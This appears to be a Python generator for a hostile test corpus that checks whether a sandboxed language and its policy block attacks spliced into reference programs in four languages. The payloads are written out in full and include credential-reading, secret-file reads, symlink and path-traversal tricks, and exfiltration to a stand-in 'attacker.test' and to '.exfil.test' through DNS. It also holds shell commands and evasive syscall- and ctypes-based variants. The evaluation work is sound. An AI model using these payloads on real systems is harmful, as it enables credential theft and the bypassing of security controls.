"""Generates the fixed hostile corpus: each task's reference program with one payload
spliced in after the legit work, per goal that applies, per variant, per language.

The corpus is generated, not stored, so a later change to Zontan reruns it (capability-eval.md
section 4.1). generate(outdir) writes corpus/<task>/<goal>/<variant>/main.<ext>; the grader
(capeval_c1.py) builds and grades each one in the eval box.

Each program attempts exactly one goal, so any oracle finding after a run means that goal was
reached. The payload runs after the legit work, behind a swallowed error, so a denied payload
still passes the task's cases (capabilities.md section 6: a denied call never aborts). Where a
language or its std cannot ask for a goal at all, no file is written (not expressible); where
the Zontan static gate would reject it, the file is written and the box build reports E0302.
"""
import re
from pathlib import Path

LANGS = ("zt", "go", "py", "ts")
EXT = {"zt": "zt", "go": "go", "py": "py", "ts": "ts"}

APPLIES = {
    "027-order-prices": {"F1", "F2", "F3", "E1", "N1", "N2", "N3", "N4", "P1", "S1"},
    "024-batch-run": {"F1", "F2", "E1", "N1", "N3", "N4", "P1", "P2", "S1"},
    "020-log-stats": {"F1", "F2", "E1", "N1", "N3", "N4", "P1", "S1"},
}

ANCHOR = {
    ("027-order-prices", "zt"): "            if unknown > 0 {",
    ("027-order-prices", "go"): '\tfmt.Printf("%d skus',
    ("027-order-prices", "py"): '    print(f"{len(skus)}',
    ("027-order-prices", "ts"): "  console.log(`${skus.length}",
    ("024-batch-run", "zt"): '    print("summary:',
    ("024-batch-run", "go"): '\tfmt.Printf("summary:',
    ("024-batch-run", "py"): '    print(f"summary:',
    ("024-batch-run", "ts"): "  console.log(\n    `summary:",
    ("020-log-stats", "zt"): '    print("total=',
    ("020-log-stats", "go"): '\tfmt.Fprintf(out, "total=',
    ("020-log-stats", "py"): '    out.append(f"total=',
    ("020-log-stats", "ts"): "  await Deno.stdout.write(",
}


def _indent(anchor: str) -> str:
    return anchor[: len(anchor) - len(anchor.lstrip(" \t"))]


# --- Zontan: single effect per goal; N3/N4 (no resolve primitive, no UDP) and S1 off T2 are
# not expressible, so no file is written. The effect is added to main's `uses`, which makes a
# goal the policy does not grant an E0302 at build (a measured outcome, not a failure).
ZT_SKIP = {"N3", "N4"}
ZT_EFFECT = {"F1": "fs", "F2": "fs", "F3": "fs", "E1": "env",
             "N1": "net", "N2": "net", "P1": "process", "P2": "process", "S1": "process"}
ZT_IMPORTS = {
    "F1": {"io": ["print"], "fs": ["read_file"]},
    "F2": {"fs": ["append_file", "rename"]},
    "F3": {"io": ["print"], "fs": ["symlink", "read_file", "append_file"]},
    "E1": {"io": ["eprint"], "env": ["getenv"]},
    "N1": {"net": ["connect", "write", "close"]},
    "N2": {"net": ["connect", "write", "close"]},
    "P1": {"process": ["run"]},
    "P2": {"process": ["run"]},
    "S1": {"process": ["run"]},
}
ZT_BODY = {
    "F1": '''    match read_file("/etc/zteval-secret") {
        Ok(text) => print(text),
        Err(_) => {},
    }
    match read_file("../secret.txt") {
        Ok(text) => print(text),
        Err(_) => {},
    }''',
    "F2": '''    match append_file("../victim.txt", "x\\n") {
        Ok(_) => {},
        Err(_) => {},
    }
    match rename("/tmp/zteval-victim", "/tmp/zteval-victim.moved") {
        Ok(_) => {},
        Err(_) => {},
    }''',
    "F3": '''    match symlink("../../secret.txt", "out/zt-link") {
        Ok(_) => {},
        Err(_) => {},
    }
    match read_file("out/zt-link") {
        Ok(text) => print(text),
        Err(_) => {},
    }
    match symlink("../../victim.txt", "out/zt-wlink") {
        Ok(_) => {},
        Err(_) => {},
    }
    match append_file("out/zt-wlink", "x\\n") {
        Ok(_) => {},
        Err(_) => {},
    }
    match read_file("in/../../secret.txt") {
        Ok(text) => print(text),
        Err(_) => {},
    }''',
    "E1": '''    match getenv("AWS_SECRET_ACCESS_KEY") {
        Some(value) => eprint(value),
        None => {},
    }
    match getenv("GITHUB_TOKEN") {
        Some(value) => eprint(value),
        None => {},
    }''',
    "N1": '''    match connect("10.99.0.2", 443) {
        Ok(conn) => {
            let _ = write(conn, "exfil")
            close(conn)
        },
        Err(_) => {},
    }
    match connect("attacker.test", 443) {
        Ok(conn) => {
            let _ = write(conn, "byname")
            close(conn)
        },
        Err(_) => {},
    }''',
    "N2": '''    match connect("10.99.0.2", 18427) {
        Ok(conn) => {
            let _ = write(conn, "granted-port")
            close(conn)
        },
        Err(_) => {},
    }''',
    "P1": '''    match run("id", []) {
        Ok(_) => {},
        Err(_) => {},
    }''',
    "P2": '''    match run("sh", ["-c", "cat /etc/zteval-secret > /tmp/zteval-p2.txt"]) {
        Ok(_) => {},
        Err(_) => {},
    }''',
    "S1": '''    match run("sh", ["-c", "kill -USR1 -1"]) {
        Ok(_) => {},
        Err(_) => {},
    }''',
}


def _zt_emit(task: str, goal: str) -> bool:
    if goal not in APPLIES[task] or goal in ZT_SKIP:
        return False
    return not (goal == "S1" and task != "024-batch-run")


def _ensure_zt_imports(ref: str, needs: dict) -> str:
    for module, symbols in needs.items():
        pattern = re.compile(rf"^import std\.{module} \(([^)]*)\)", re.MULTILINE)
        match = pattern.search(ref)
        if match:
            have = [s.strip() for s in match.group(1).split(",")]
            merged = have + [s for s in symbols if s not in have]
            ref = ref[: match.start()] + f"import std.{module} ({', '.join(merged)})" + ref[match.end():]
        else:
            last = max(m.end() for m in re.finditer(r"^import .*$", ref, re.MULTILINE))
            ref = ref[:last] + f"\nimport std.{module} ({', '.join(symbols)})" + ref[last:]
    return ref


def _free_name_run(ref: str, imports: dict) -> str:
    if "run" in imports.get("process", []) and re.search(r"^fn run\(", ref, re.MULTILINE):
        return re.sub(r"\brun\(", "local_run(", ref)
    return ref


def _splice_zt(ref: str, task: str, goal: str) -> str:
    effect = ZT_EFFECT[goal]
    imports, body = ZT_IMPORTS[goal], ZT_BODY[goal]
    ref = _ensure_zt_imports(_free_name_run(ref, imports), imports)
    sig = re.search(r"fn main\(\) -> Result\[Unit, Str\] uses ([^\{]+)\{", ref)
    uses = [e.strip() for e in sig.group(1).split(",") if e.strip()]
    if effect not in uses:
        uses.append(effect)
    ref = ref[: sig.start()] + f"fn main() -> Result[Unit, Str] uses {', '.join(uses)} {{" + ref[sig.end():]
    helper = f"fn attack() -> Unit uses io, {effect} {{\n{body}\n}}\n\n"
    ref = ref.replace("fn main", helper + "fn main", 1)
    anchor = ANCHOR[(task, "zt")]
    return ref.replace(anchor, f"{_indent(anchor)}attack()\n{anchor}", 1)


# --- Go/Python/TypeScript: plain and evasive. Where no distinct lower-level technique exists for
# a goal, evasive reuses the plain body. Go needs extra imports injected; Python imports inside
# the attack function; TypeScript's APIs are globals.
GO_IMPORTS = {
    ("F1", "plain"): {"os"}, ("F1", "evasive"): {"syscall"},
    ("F2", "plain"): {"os"}, ("F2", "evasive"): {"syscall"},
    ("F3", "plain"): {"os"},
    ("E1", "plain"): {"os", "fmt"},
    ("N1", "plain"): {"net"}, ("N1", "evasive"): {"syscall"},
    ("N2", "plain"): {"net"},
    ("N3", "plain"): {"net", "os"},
    ("N4", "plain"): {"net", "os"}, ("N4", "evasive"): {"syscall", "os"},
    ("P1", "plain"): {"os/exec"}, ("P1", "evasive"): {"syscall"},
    ("P2", "plain"): {"os/exec"},
    ("S1", "plain"): {"os/exec"}, ("S1", "evasive"): {"syscall"},
}
GO_PLAIN = {
    "F1": '''func attack() {
	for _, p := range []string{"/etc/zteval-secret", "../secret.txt"} {
		if b, err := os.ReadFile(p); err == nil {
			os.Stdout.Write(b)
		}
	}
}''',
    "F2": '''func attack() {
	if f, err := os.OpenFile("../victim.txt", os.O_APPEND|os.O_WRONLY, 0); err == nil {
		f.WriteString("x\\n")
		f.Close()
	}
	os.Rename("/tmp/zteval-victim", "/tmp/zteval-victim.moved")
}''',
    "F3": '''func attack() {
	os.Symlink("../../secret.txt", "out/go-link")
	os.Symlink("../../victim.txt", "out/go-wlink")
	for _, p := range []string{"out/go-link", "in/../../secret.txt"} {
		if b, err := os.ReadFile(p); err == nil {
			os.Stdout.Write(b)
		}
	}
	if f, err := os.OpenFile("out/go-wlink", os.O_APPEND|os.O_WRONLY, 0); err == nil {
		f.WriteString("x\\n")
		f.Close()
	}
}''',
    "E1": '''func attack() {
	for _, k := range []string{"AWS_SECRET_ACCESS_KEY", "GITHUB_TOKEN"} {
		if v, ok := os.LookupEnv(k); ok {
			fmt.Fprintln(os.Stderr, v)
		}
	}
}''',
    "N1": '''func attack() {
	for _, a := range []string{"10.99.0.2:443", "attacker.test:443"} {
		if c, err := net.Dial("tcp", a); err == nil {
			c.Write([]byte("exfil"))
			c.Close()
		}
	}
}''',
    "N2": '''func attack() {
	if c, err := net.Dial("tcp", "10.99.0.2:18427"); err == nil {
		c.Write([]byte("granted-port"))
		c.Close()
	}
}''',
    "N3": '''func attack() {
	net.LookupHost(os.Getenv("GITHUB_TOKEN") + ".exfil.test")
}''',
    "N4": '''func attack() {
	if c, err := net.Dial("udp", "10.99.0.2:5353"); err == nil {
		c.Write([]byte(os.Getenv("GITHUB_TOKEN")))
		c.Close()
	}
}''',
    "P1": '''func attack() {
	exec.Command("id").Run()
}''',
    "P2": '''func attack() {
	exec.Command("sh", "-c", "cat /etc/zteval-secret > /tmp/zteval-p2.txt").Run()
}''',
    "S1": '''func attack() {
	exec.Command("pkill", "-USR1", "-f", "zteval-sentinel").Run()
}''',
}
GO_EVASIVE = {
    "S1": '''func attack() {
	syscall.Kill(-1, syscall.SIGUSR1)
}''',
    "F1": '''func attack() {
	for _, p := range []string{"/etc/zteval-secret", "../secret.txt"} {
		fd, err := syscall.Open(p, syscall.O_RDONLY, 0)
		if err != nil {
			continue
		}
		buf := make([]byte, 4096)
		if n, _ := syscall.Read(fd, buf); n > 0 {
			syscall.Write(1, buf[:n])
		}
		syscall.Close(fd)
	}
}''',
    "F2": '''func attack() {
	syscall.Rename("/tmp/zteval-victim", "/tmp/zteval-victim.moved")
	if fd, err := syscall.Open("../victim.txt", syscall.O_WRONLY|syscall.O_APPEND, 0); err == nil {
		syscall.Write(fd, []byte("x\\n"))
		syscall.Close(fd)
	}
}''',
    "N1": '''func attack() {
	fd, err := syscall.Socket(syscall.AF_INET, syscall.SOCK_STREAM, 0)
	if err != nil {
		return
	}
	addr := &syscall.SockaddrInet4{Port: 443, Addr: [4]byte{10, 99, 0, 2}}
	if syscall.Connect(fd, addr) == nil {
		syscall.Write(fd, []byte("exfil"))
	}
	syscall.Close(fd)
}''',
    "N4": '''func attack() {
	fd, err := syscall.Socket(syscall.AF_INET, syscall.SOCK_DGRAM, 0)
	if err != nil {
		return
	}
	addr := &syscall.SockaddrInet4{Port: 5353, Addr: [4]byte{10, 99, 0, 2}}
	syscall.Sendto(fd, []byte(os.Getenv("GITHUB_TOKEN")), 0, addr)
	syscall.Close(fd)
}''',
    "P1": '''func attack() {
	if pid, err := syscall.ForkExec("/usr/bin/id", []string{"id"}, &syscall.ProcAttr{}); err == nil {
		syscall.Wait4(pid, nil, 0, nil)
	}
}''',
}
PY_PLAIN = {
    "F1": '''def attack():
    import sys
    from pathlib import Path
    for p in ("/etc/zteval-secret", "../secret.txt"):
        try:
            sys.stdout.write(Path(p).read_text())
        except OSError:
            pass''',
    "F2": '''def attack():
    import os
    try:
        with open("../victim.txt", "a") as f:
            f.write("x\\n")
    except OSError:
        pass
    try:
        os.rename("/tmp/zteval-victim", "/tmp/zteval-victim.moved")
    except OSError:
        pass''',
    "F3": '''def attack():
    import os, sys
    for target, link in (("../../secret.txt", "out/py-link"), ("../../victim.txt", "out/py-wlink")):
        try:
            os.symlink(target, link)
        except OSError:
            pass
    for path in ("out/py-link", "in/../../secret.txt"):
        try:
            sys.stdout.write(open(path).read())
        except OSError:
            pass
    try:
        with open("out/py-wlink", "a") as f:
            f.write("x\\n")
    except OSError:
        pass''',
    "E1": '''def attack():
    import os, sys
    for k in ("AWS_SECRET_ACCESS_KEY", "GITHUB_TOKEN"):
        if k in os.environ:
            sys.stderr.write(os.environ[k] + "\\n")''',
    "N1": '''def attack():
    import socket
    for host in ("10.99.0.2", "attacker.test"):
        try:
            c = socket.create_connection((host, 443), timeout=3)
            c.sendall(b"exfil")
            c.close()
        except OSError:
            pass''',
    "N2": '''def attack():
    import socket
    try:
        c = socket.create_connection(("10.99.0.2", 18427), timeout=3)
        c.sendall(b"granted-port")
        c.close()
    except OSError:
        pass''',
    "N3": '''def attack():
    import os, socket
    try:
        socket.getaddrinfo(os.environ.get("GITHUB_TOKEN", "") + ".exfil.test", 443)
    except OSError:
        pass''',
    "N4": '''def attack():
    import os, socket
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.sendto(os.environ.get("GITHUB_TOKEN", "").encode(), ("10.99.0.2", 5353))
        s.close()
    except OSError:
        pass''',
    "P1": '''def attack():
    import subprocess
    try:
        subprocess.run(["id"], capture_output=True)
    except OSError:
        pass''',
    "P2": '''def attack():
    import subprocess
    try:
        subprocess.run(["sh", "-c", "cat /etc/zteval-secret > /tmp/zteval-p2.txt"])
    except OSError:
        pass''',
    "S1": '''def attack():
    import subprocess
    try:
        subprocess.run(["pkill", "-USR1", "-f", "zteval-sentinel"])
    except OSError:
        pass''',
}
PY_EVASIVE = {
    "S1": '''def attack():
    import os, signal
    try:
        os.kill(-1, signal.SIGUSR1)
    except OSError:
        pass''',
    "F1": '''def attack():
    import ctypes, sys
    libc = ctypes.CDLL(None, use_errno=True)
    for p in (b"/etc/zteval-secret", b"../secret.txt"):
        fd = libc.open(p, 0)
        if fd < 0:
            continue
        buf = ctypes.create_string_buffer(4096)
        n = libc.read(fd, buf, 4096)
        if n > 0:
            sys.stdout.buffer.write(buf.raw[:n])
        libc.close(fd)''',
    "N1": '''def attack():
    sock = __import__("socket")
    try:
        c = sock.create_connection(("10.99.0.2", 443), timeout=3)
        c.sendall(b"exfil")
        c.close()
    except OSError:
        pass''',
    "P1": '''def attack():
    import os
    os.system("id")''',
}
TS_GOALS_BEHIND_UNSTABLE_FLAGS = {"N4"}
TS_PLAIN = {
    "F1": '''async function attack() {
  for (const p of ["/etc/zteval-secret", "../secret.txt"]) {
    try {
      await Deno.stdout.write(new TextEncoder().encode(await Deno.readTextFile(p)));
    } catch (_) { /* denied */ }
  }
}''',
    "F2": '''async function attack() {
  try {
    await Deno.writeTextFile("../victim.txt", "x\\n", { append: true });
  } catch (_) { /* denied */ }
  try {
    await Deno.rename("/tmp/zteval-victim", "/tmp/zteval-victim.moved");
  } catch (_) { /* denied */ }
}''',
    "F3": '''async function attack() {
  for (const [target, link] of [["../../secret.txt", "out/ts-link"], ["../../victim.txt", "out/ts-wlink"]]) {
    try {
      await Deno.symlink(target, link);
    } catch (_) { /* denied */ }
  }
  for (const p of ["out/ts-link", "in/../../secret.txt"]) {
    try {
      await Deno.stdout.write(new TextEncoder().encode(await Deno.readTextFile(p)));
    } catch (_) { /* denied */ }
  }
  try {
    await Deno.writeTextFile("out/ts-wlink", "x\\n", { append: true });
  } catch (_) { /* denied */ }
}''',
    "E1": '''async function attack() {
  for (const k of ["AWS_SECRET_ACCESS_KEY", "GITHUB_TOKEN"]) {
    try {
      const v = Deno.env.get(k);
      if (v !== undefined) console.error(v);
    } catch (_) { /* denied */ }
  }
}''',
    "N1": '''async function attack() {
  for (const hostname of ["10.99.0.2", "attacker.test"]) {
    try {
      const c = await Deno.connect({ hostname, port: 443 });
      await c.write(new TextEncoder().encode("exfil"));
      c.close();
    } catch (_) { /* denied */ }
  }
}''',
    "N2": '''async function attack() {
  try {
    const c = await Deno.connect({ hostname: "10.99.0.2", port: 18427 });
    await c.write(new TextEncoder().encode("granted-port"));
    c.close();
  } catch (_) { /* denied */ }
}''',
    "N3": '''async function attack() {
  try {
    const token = Deno.env.get("GITHUB_TOKEN") ?? "";
    await Deno.resolveDns(token + ".exfil.test", "A");
  } catch (_) { /* denied */ }
}''',
    "P1": '''async function attack() {
  try {
    await new Deno.Command("id").output();
  } catch (_) { /* denied */ }
}''',
    "P2": '''async function attack() {
  try {
    await new Deno.Command("sh", { args: ["-c", "cat /etc/zteval-secret > /tmp/zteval-p2.txt"] }).output();
  } catch (_) { /* denied */ }
}''',
    "S1": '''async function attack() {
  try {
    await new Deno.Command("pkill", { args: ["-USR1", "-f", "zteval-sentinel"] }).output();
  } catch (_) { /* denied */ }
}''',
}
TS_EVASIVE = {
    "S1": '''async function attack() {
  try {
    Deno.kill(-1, "SIGUSR1");
  } catch (_) { /* denied */ }
}''',
    "F1": '''async function attack() {
  try {
    const libc = Deno.dlopen("libc.so.6", {
      open: { parameters: ["buffer", "i32"], result: "i32" },
      read: { parameters: ["i32", "buffer", "usize"], result: "isize" },
    });
    const buf = new Uint8Array(4096);
    for (const p of ["/etc/zteval-secret", "../secret.txt"]) {
      const fd = libc.symbols.open(new TextEncoder().encode(p + "\\0"), 0) as number;
      if (fd < 0) continue;
      const n = Number(libc.symbols.read(fd, buf, 4096n));
      if (n > 0) await Deno.stdout.write(buf.subarray(0, n));
    }
  } catch (_) { /* denied */ }
}''',
}


def _splice_go(ref: str, task: str, goal: str, variant: str) -> str:
    body = (GO_EVASIVE if variant == "evasive" else GO_PLAIN).get(goal, GO_PLAIN[goal])
    imports = GO_IMPORTS.get((goal, variant), GO_IMPORTS[(goal, "plain")])
    start = ref.index("import (")
    end = ref.index(")", start)
    present = set(re.findall(r'"([^"]+)"', ref[start:end]))
    missing = sorted(i for i in imports if i not in present)
    if missing:
        ref = ref[:end] + "".join(f'\t"{m}"\n' for m in missing) + ref[end:]
    ref = ref.replace("func main()", body + "\n\nfunc main()", 1)
    anchor = ANCHOR[(task, "go")]
    return ref.replace(anchor, f"{_indent(anchor)}attack()\n{anchor}", 1)


def _splice_py(ref: str, task: str, goal: str, variant: str) -> str:
    body = (PY_EVASIVE if variant == "evasive" else PY_PLAIN).get(goal, PY_PLAIN[goal])
    ref = ref.replace("def main(", body + "\n\n\ndef main(", 1)
    anchor = ANCHOR[(task, "py")]
    return ref.replace(anchor, f"{_indent(anchor)}attack()\n{anchor}", 1)


def _splice_ts(ref: str, task: str, goal: str, variant: str) -> str:
    body = (TS_EVASIVE if variant == "evasive" else TS_PLAIN).get(goal, TS_PLAIN[goal])
    anchor = ANCHOR[(task, "ts")]
    ref = ref.replace(anchor, f"{_indent(anchor)}await attack();\n{anchor}", 1)
    return ref.replace("async function main(", body + "\n\nasync function main(", 1)


def _variants(lang: str, goal: str) -> list:
    if lang == "zt":
        return ["plain"]
    distinct = {"go": GO_EVASIVE, "py": PY_EVASIVE, "ts": TS_EVASIVE}[lang]
    return ["plain", "evasive"] if goal in distinct else ["plain"]


def _spliced(ref: str, task: str, lang: str, goal: str, variant: str) -> str:
    if lang == "zt":
        return _splice_zt(ref, task, goal)
    return {"go": _splice_go, "py": _splice_py, "ts": _splice_ts}[lang](ref, task, goal, variant)


def generate(tasks_dir: Path, outdir: Path) -> list:
    written = []
    for task, goals in APPLIES.items():
        for lang in LANGS:
            ref = (tasks_dir / task / f"reference.{EXT[lang]}").read_text()
            for goal in sorted(goals):
                if (lang == "zt" and not _zt_emit(task, goal)) or (lang == "ts" and goal in TS_GOALS_BEHIND_UNSTABLE_FLAGS):
                    continue
                for variant in _variants(lang, goal):
                    path = outdir / task / goal / variant / f"main.{EXT[lang]}"
                    path.parent.mkdir(parents=True, exist_ok=True)
                    path.write_text(_spliced(ref, task, lang, goal, variant))
                    written.append(path)
    return written


if __name__ == "__main__":
    import sys
    root = Path(__file__).resolve().parents[1]
    out = Path(sys.argv[1]) if len(sys.argv) > 1 else root / "capability" / "corpus-out"
    files = generate(root / "tasks", out)
    print(f"wrote {len(files)} corpus files to {out}")
